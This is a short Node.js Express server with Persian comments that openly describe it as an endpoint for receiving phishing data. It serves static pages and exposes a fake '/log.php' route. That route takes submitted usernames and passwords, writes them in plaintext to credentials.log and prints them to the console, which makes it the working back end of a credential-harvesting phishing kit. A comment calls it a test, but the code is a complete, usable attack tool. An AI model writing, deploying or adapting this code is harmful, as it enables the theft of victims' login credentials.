const express = require('express');
const fs = require('fs');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 10000;

// سرویس فایل‌های استاتیک (HTML, CSS, JS)
app.use(express.static(path.join(__dirname, 'public')));

// API endpoint برای دریافت داده‌های فیشینگ
app.post('/log.php', express.json(), (req, res) => {
    const { username, password } = req.body;
    
    // ذخیره داده‌ها در یک فایل متنی (برای تست)
    const logData = `Username: ${username}, Password: ${password}\n`;
    fs.appendFileSync('credentials.log', logData);
    
    console.log(`New login attempt: ${username} / ${password}`);
    res.send('OK');
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
